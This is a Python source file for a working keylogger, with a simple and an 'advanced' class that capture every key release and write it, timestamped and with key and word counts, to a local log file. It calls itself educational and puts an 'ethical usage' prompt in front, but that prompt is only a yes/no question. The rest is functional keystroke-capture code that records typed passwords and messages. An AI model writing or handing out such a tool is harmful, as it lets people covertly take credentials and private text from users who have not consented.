import keyboard
import datetime
import os
from threading import Timer
from sys import platform

# ethical_check.py
def ethical_check():
    """Verify ethical usage before running"""
    print("ETHICAL USAGE AGREEMENT")
    print("=" * 50)
    print("KEYLOGGER ETHICAL GUIDELINES:")
    print("1. ONLY use on devices you OWN")
    print("2. Get EXPLICIT PERMISSION from device owners")
    print("3. Use for LEGITIMATE purposes only:")
    print("   - Personal productivity monitoring")
    print("   - Company devices with written policy")
    print("4. NEVER use for malicious purposes")
    print("5. Respect privacy laws in your jurisdiction")
    print("=" * 50)
    
    agreement = input("Do you agree to these terms? (yes/no): ").lower().strip()
    return agreement == 'yes'

if __name__ == "__main__":
    if ethical_check():
        print("Ethical check passed. You may proceed.")
    else:
        print("Ethical check failed. Program terminated.")
        exit(1)

class SimpleKeylogger:
    def __init__(self, log_file="keylog.txt", report_interval=60):
        self.log_file = log_file
        self.report_interval = report_interval
        self.log = ""
        self.start_dt = datetime.datetime.now()
        self.start_time = self.start_dt.strftime('%Y-%m-%d %H:%M:%S')
        
        # Create log header
        self.create_log_header()
        
    def create_log_header(self):
        """Create a header in the log file with start time and system info"""
        header = f"\n{'='*50}\n"
        header += f"Keylogger Started: {self.start_time}\n"
        header += f"Platform: {platform}\n"
        header += f"{'='*50}\n\n"
        
        with open(self.log_file, "a") as f:
            f.write(header)
    
    def callback(self, event):
        """Callback function for each key press"""
        key = event.name
        
        # Handle special keys
        if len(key) > 1:
            if key == "space":
                key = " "
            elif key == "enter":
                key = "[ENTER]\n"
            elif key == "decimal":
                key = "."
            else:
                key = f"[{key.upper()}]"
        
        self.log += key
    
    def report(self):
        """Save the logged keys to file and reset the log"""
        if self.log:
            timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            
            with open(self.log_file, "a") as f:
                f.write(f"[{timestamp}] ")
                f.write(self.log)
                f.write("\n")
            
            self.log = ""
        
        # Schedule the next report
        timer = Timer(interval=self.report_interval, function=self.report)
        timer.daemon = True
        timer.start()
    
    def start(self):
        """Start the keylogger"""
        try:
            # Register the callback for key presses
            keyboard.on_release(callback=self.callback)
            
            # Start reporting
            self.report()
            
            print(f"Keylogger started. Logging to: {self.log_file}")
            print("Press Ctrl+C to stop...")
            
            # Keep the program running
            keyboard.wait()
            
        except KeyboardInterrupt:
            self.stop()
        except Exception as e:
            print(f"Error: {e}")
            self.stop()
    
    def stop(self):
        """Stop the keylogger and save remaining logs"""
        print("\nStopping keylogger...")
        
        # Save any remaining logs
        if self.log:
            timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            with open(self.log_file, "a") as f:
                f.write(f"[{timestamp}] ")
                f.write(self.log)
                f.write("\n")
        
        # Add footer
        end_time = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        footer = f"\n{'='*50}\n"
        footer += f"Keylogger Stopped: {end_time}\n"
        footer += f"{'='*50}\n"
        
        with open(self.log_file, "a") as f:
            f.write(footer)
        
        print(f"Keylogger stopped. Log file: {self.log_file}")

# Enhanced version with additional features
class AdvancedKeylogger(SimpleKeylogger):
    def __init__(self, log_file="keylog_advanced.txt", report_interval=30):
        super().__init__(log_file, report_interval)
        self.word_count = 0
        self.key_count = 0
        
    def callback(self, event):
        """Enhanced callback with word counting"""
        key = event.name
        
        # Handle special keys
        if len(key) > 1:
            if key == "space":
                key = " "
                self.word_count += 1
            elif key == "enter":
                key = "[ENTER]\n"
                self.word_count += 1
            elif key == "decimal":
                key = "."
            else:
                key = f"[{key.upper()}]"
        
        self.log += key
        self.key_count += 1
    
    def report(self):
        """Enhanced reporting with statistics"""
        if self.log:
            timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            
            with open(self.log_file, "a") as f:
                f.write(f"[{timestamp}] ")
                f.write(self.log)
                f.write(f" | Keys: {self.key_count}, Words: {self.word_count}")
                f.write("\n")
            
            # Reset for next interval
            self.log = ""
            self.key_count = 0
            self.word_count = 0
        
        # Schedule next report
        timer = Timer(interval=self.report_interval, function=self.report)
        timer.daemon = True
        timer.start()

# Usage example and safety measures
if __name__ == "__main__":
    import sys
    
    print("=" * 60)
    print("EDUCATIONAL KEYLOGGER DEMONSTRATION")
    print("=" * 60)
    print("WARNING: This program records keystrokes.")
    print("Only use on systems you own with proper permissions.")
    print("=" * 60)
    
    # Safety confirmation
    response = input("Do you have permission to run this? (yes/no): ").lower().strip()
    
    if response != 'yes':
        print("Exiting. Only run with proper permissions.")
        sys.exit(1)
    
    # Choose keylogger type
    print("\nChoose keylogger type:")
    print("1. Simple Keylogger")
    print("2. Advanced Keylogger (with statistics)")
    
    choice = input("Enter choice (1 or 2): ").strip()
    
    if choice == "1":
        keylogger = SimpleKeylogger(log_file="simple_keylog.txt", report_interval=60)
    elif choice == "2":
        keylogger = AdvancedKeylogger(log_file="advanced_keylog.txt", report_interval=30)
    else:
        print("Invalid choice. Using simple keylogger.")
        keylogger = SimpleKeylogger(log_file="simple_keylog.txt", report_interval=60)
    
    print(f"\nStarting keylogger...")
    print(f"Log file: {keylogger.log_file}")
    print(f"Report interval: {keylogger.report_interval} seconds")
    print("Press Ctrl+C to stop the keylogger\n")
    
    try:
        keylogger.start()
    except Exception as e:
        print(f"Error occurred: {e}")
        keylogger.stop()